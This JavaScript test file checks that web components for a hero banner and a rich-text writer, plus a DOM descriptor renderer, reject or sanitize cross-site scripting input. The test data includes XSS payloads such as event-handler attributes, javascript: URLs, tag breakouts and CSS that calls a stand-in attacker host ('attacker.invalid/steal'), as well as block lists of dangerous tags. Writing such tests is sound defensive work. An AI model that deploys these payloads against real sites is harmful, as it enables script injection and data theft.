import test from 'node:test';
import assert from 'node:assert/strict';
import { JSDOM, VirtualConsole } from 'jsdom';
import { createRmtDomDescriptorRenderer, RMT_DOM_SSR_SHELL_REQUEST_SCHEMA } from '../../xtendrmt/rmt-dom-descriptor-renderer.js';

const consoleTarget = new VirtualConsole();
const dom = new JSDOM('<!doctype html><main></main>', { url: 'https://xtend.invalid/', pretendToBeVisual: true, virtualConsole: consoleTarget });
for (const name of ['window', 'document', 'HTMLElement', 'Element', 'Node', 'CustomEvent', 'MutationObserver', 'customElements', 'localStorage']) globalThis[name] = dom.window[name];
const { XHero } = await import('../../components/xhero.definition.js');
const { XWriter } = await import('../../components/xwriter.definition.js');
const { xtendState } = await import('../../components/xtend-state.definition.js');
customElements.define('x-hero', XHero);
customElements.define('x-writer', XWriter);

const payload = '<style>@import "https://attacker.invalid/steal";</style><svg onload="alert(1)"></svg><p onclick="alert(1)">Safe <strong>text</strong><a href="java&#x73;cript:alert(1)">link</a><img src="/image.png" onerror="alert(1)"></p>';
function assertSafeEditor(writer) {
  const editor = writer.shadowRoot.querySelector('.editor');
  assert.equal(editor.querySelector('style,svg,math,script,form,template,iframe,object,embed'), null);
  for (const element of editor.querySelectorAll('*')) for (const attribute of element.attributes) {
    assert.ok(!/^on/i.test(attribute.name));
    assert.ok(!['style', 'srcdoc', 'srcset'].includes(attribute.name));
    if (['href', 'src'].includes(attribute.name)) assert.ok(!/^(?:javascript|data|vbscript):/i.test(attribute.value));
  }
  assert.equal(editor.querySelector('strong').textContent, 'text');
  assert.equal(editor.querySelector('img').getAttribute('src'), '/image.png');
}

test('Classic Hero rejects raw-text breakouts from every presentation attribute before replacing its DOM', () => {
  const hero = document.createElement('x-hero');
  hero.render();
  const attacks = {
    background: 'red;</style><img src=x onerror=alert(1)>',
    'background-light': '</style><script>alert(1)</script>',
    'background-dark': 'url(https://attacker.invalid/collect)',
    'background-image': "x');}</style><img src=x onerror=alert(1)>",
    align: '</style><img src=x onerror=alert(1)>',
    'vertical-align': 'top; background:url(https://attacker.invalid/collect)',
    'overlay-light': 'url(https://attacker.invalid/collect)',
    'overlay-dark': '</style><script>alert(1)</script>',
    'font-color': 'red; background:url(https://attacker.invalid/collect)',
    'font-color-light': '</style><img src=x onerror=alert(1)>',
    'font-color-dark': 'expression(alert(1))'
  };
  for (const [attribute, value] of Object.entries(attacks)) {
    const before = hero.shadowRoot.innerHTML;
    // Custom-element attribute reactions report errors to the window. An
    // explicit render must reject the same value without touching its shell.
    hero.setAttribute(attribute, value);
    assert.throws(() => hero.render(), TypeError, attribute);
    assert.equal(hero.shadowRoot.innerHTML, before, attribute);
    assert.equal(hero.shadowRoot.querySelector('img,script,iframe'), null, attribute);
    hero.removeAttribute(attribute);
  }
  for (const value of ['javascript:alert(1)', 'data:image/svg+xml,<svg onload=alert(1)>']) {
    hero.setAttribute('background-image', value);
    assert.throws(() => hero.render(), TypeError);
    assert.equal(hero.shadowRoot.querySelector('.hero').style.backgroundImage, '');
    hero.removeAttribute('background-image');
  }
});

test('Classic Hero preserves safe colors, URL images, alignment and theme updates through CSSOM', () => {
  const hero = document.createElement('x-hero');
  for (const [name, value] of Object.entries({ background: '#112233', 'background-light': '#123456', 'background-dark': '#654321', 'font-color-dark': '#ffffff', 'overlay-dark': 'rgba(0, 0, 0, 0.4)', 'background-image': '/hero.png', align: 'left', 'vertical-align': 'bottom', overlay: '' })) hero.setAttribute(name, value);
  hero.render();
  const section = hero.shadowRoot.querySelector('.hero');
  assert.equal(section.style.backgroundColor, 'rgb(18, 52, 86)');
  assert.match(section.style.backgroundImage, /https:\/\/xtend\.invalid\/hero\.png/);
  assert.equal(section.style.justifyContent, 'flex-start');
  assert.equal(section.style.alignItems, 'flex-end');
  assert.equal(section.style.textAlign, 'left');
  assert.ok(section.classList.contains('has-bgimg'));
  assert.ok(!hero.shadowRoot.querySelector('style').textContent.includes('/hero.png'));
  document.documentElement.setAttribute('data-theme', 'dark');
  try {
    hero.applyTheme();
    assert.equal(hero.shadowRoot.querySelector('.hero'), section);
    assert.equal(section.style.backgroundColor, 'rgb(101, 67, 33)');
    assert.equal(hero.style.getPropertyValue('--hero-text'), '#ffffff');
    assert.equal(hero.style.getPropertyValue('--overlay-color'), 'rgba(0, 0, 0, 0.4)');
  } finally { document.documentElement.removeAttribute('data-theme'); }
});

test('Classic Writer sanitizes public values, shared-state updates and local-storage restoration', async () => {
  const writer = document.createElement('x-writer');
  writer.value = payload;
  assertSafeEditor(writer);
  writer.value = null;
  assert.equal(writer.value, '');
  // Keep the actual Classic connection/state subscription. These unrelated
  // hooks load optional Markdown and document-level UI listeners.
  writer.loadMarkdownLib = async () => {};
  writer.registerEvents = () => {};
  writer._observeThemeChange = () => {};
  await writer.connectedCallback();
  try {
    xtendState.set('xwriter-content', payload);
    assertSafeEditor(writer);
    writer.storageKey = 'writer-security-091';
    localStorage.setItem(writer.storageKey, JSON.stringify({ html: payload }));
    writer.value = '';
    writer.loadFromLocalStorage();
    assertSafeEditor(writer);
    assert.equal(xtendState.get('xwriter-content'), writer.value);
    const paragraph = writer.shadowRoot.querySelector('.editor p');
    writer.value = writer.value;
    assert.equal(writer.shadowRoot.querySelector('.editor p'), paragraph, 'Identical sanitized values preserve content nodes.');
  } finally {
    writer.disconnectedCallback();
    localStorage.removeItem(writer.storageKey);
    xtendState.clear();
  }
});

test('Classic Writer fails closed when no HTML parser is available', () => {
  const writer = document.createElement('x-writer');
  writer.value = '<p>Previous content</p>';
  document.implementation.createHTMLDocument('No window').adoptNode(writer);
  assert.equal(writer.ownerDocument.defaultView, null);
  const before = writer.shadowRoot.innerHTML;
  assert.throws(() => { writer.value = payload; }, /sanitizer unavailable/);
  assert.equal(writer.shadowRoot.innerHTML, before);
});

test('Classic Writer retains the sanitizer TrustedHTML object at the innerHTML sink', () => {
  const trustedDom = new JSDOM('', { url: 'https://xtend.invalid/' });
  // A branded host stand-in lets this Node test observe object preservation;
  // enforcement itself belongs to the Chromium security gate.
  class TrustedHTML {
    constructor(value) { this.value = value; }
    toString() { return this.value; }
  }
  trustedDom.window.trustedTypes = {
    createPolicy: () => ({ createHTML: value => new TrustedHTML(value), createScriptURL: value => value }),
    isHTML: value => value instanceof TrustedHTML
  };
  const writer = document.createElement('x-writer');
  trustedDom.window.document.adoptNode(writer);
  const editor = writer.shadowRoot.querySelector('.editor');
  const innerHTML = Object.getOwnPropertyDescriptor(trustedDom.window.Element.prototype, 'innerHTML');
  const assigned = [];
  Object.defineProperty(editor, 'innerHTML', {
    get() { return innerHTML.get.call(this); },
    set(value) { assigned.push(value); innerHTML.set.call(this, value); }
  });
  try {
    writer.value = payload;
    assert.equal(assigned.length, 1);
    assert.ok(trustedDom.window.trustedTypes.isHTML(assigned[0]));
    assertSafeEditor(writer);
    writer.value = writer.value;
    assert.equal(assigned.length, 1, 'Equality checks do not replace safe content or coerce the sink value.');
  } finally { trustedDom.window.close(); }
});

const blockedTags = ['style', 'form', 'svg', 'math', 'template', 'xmp', 'noembed', 'noframes', 'plaintext', 'noscript'];
test('browser descriptor preflight and rendering reject active tags before any DOM creation', () => {
  const root = document.createElement('main');
  root.appendChild(document.createTextNode('Existing content'));
  const renderer = createRmtDomDescriptorRenderer({ documentTarget: document });
  const createElement = document.createElement;
  let created = 0;
  document.createElement = function(...args) { created++; return createElement.apply(this, args); };
  try {
    for (const tag of blockedTags) {
      const descriptors = [{ type: 'element', tag: 'p', text: 'safe' }, { type: 'element', tag: 'section', children: [{ type: 'element', tag, text: `</${tag}><img src=x onerror=alert(1)>` }] }];
      const input = { operation: 'reconcile-children', target: root, descriptors };
      for (const action of [() => renderer.preflight(input), () => renderer.commit(input), () => renderer.render(root, descriptors), () => renderer.renderNode(descriptors)]) {
        assert.throws(action, { code: 'rmt.dom.tag.unsafe' }, tag);
        assert.equal(root.textContent, 'Existing content', tag);
        assert.equal(root.childNodes.length, 1, tag);
        assert.equal(created, 0, tag);
      }
    }
  } finally { document.createElement = createElement; renderer.dispose(); }
});

test('native SSR rejects raw-text tags before rendering any sibling and preserves escaped safe text', () => {
  const root = document.createElement('main');
  const renderer = createRmtDomDescriptorRenderer({ documentTarget: document });
  const createElement = document.createElement;
  let created = 0;
  document.createElement = function(...args) { created++; return createElement.apply(this, args); };
  try {
    for (const tag of blockedTags) {
      assert.throws(() => renderer.renderSsrShell({ schema: RMT_DOM_SSR_SHELL_REQUEST_SCHEMA, target: root, descriptors: [{ type: 'element', tag: 'p', text: 'safe' }, { type: 'element', tag, children: [{ type: 'text', text: `</${tag}><img src=x onerror=alert(1)>` }] }] }), { code: 'rmt.dom.tag.unsafe' }, tag);
      assert.equal(root.childNodes.length, 0, tag);
      assert.equal(created, 0, tag);
    }
    renderer.renderSsrShell({ schema: RMT_DOM_SSR_SHELL_REQUEST_SCHEMA, target: root, descriptors: [{ type: 'element', tag: 'section', children: [{ type: 'element', tag: 'p', text: '<img src=x onerror=alert(1)>' }, { type: 'element', tag: 'textarea', properties: { value: '</textarea><script>alert(1)</script>' } }, { type: 'element', tag: 'strong', text: 'safe content' }] }] });
    const parsed = JSDOM.fragment(root.innerHTML);
    assert.equal(parsed.querySelector('script,img,style,svg'), null);
    assert.equal(parsed.querySelector('p').textContent, '<img src=x onerror=alert(1)>');
    assert.equal(parsed.querySelector('textarea').value, '</textarea><script>alert(1)</script>');
    assert.equal(parsed.querySelector('strong').textContent, 'safe content');
  } finally { document.createElement = createElement; renderer.dispose(); }
});

test.after(() => { xtendState.clear(); dom.window.close(); });
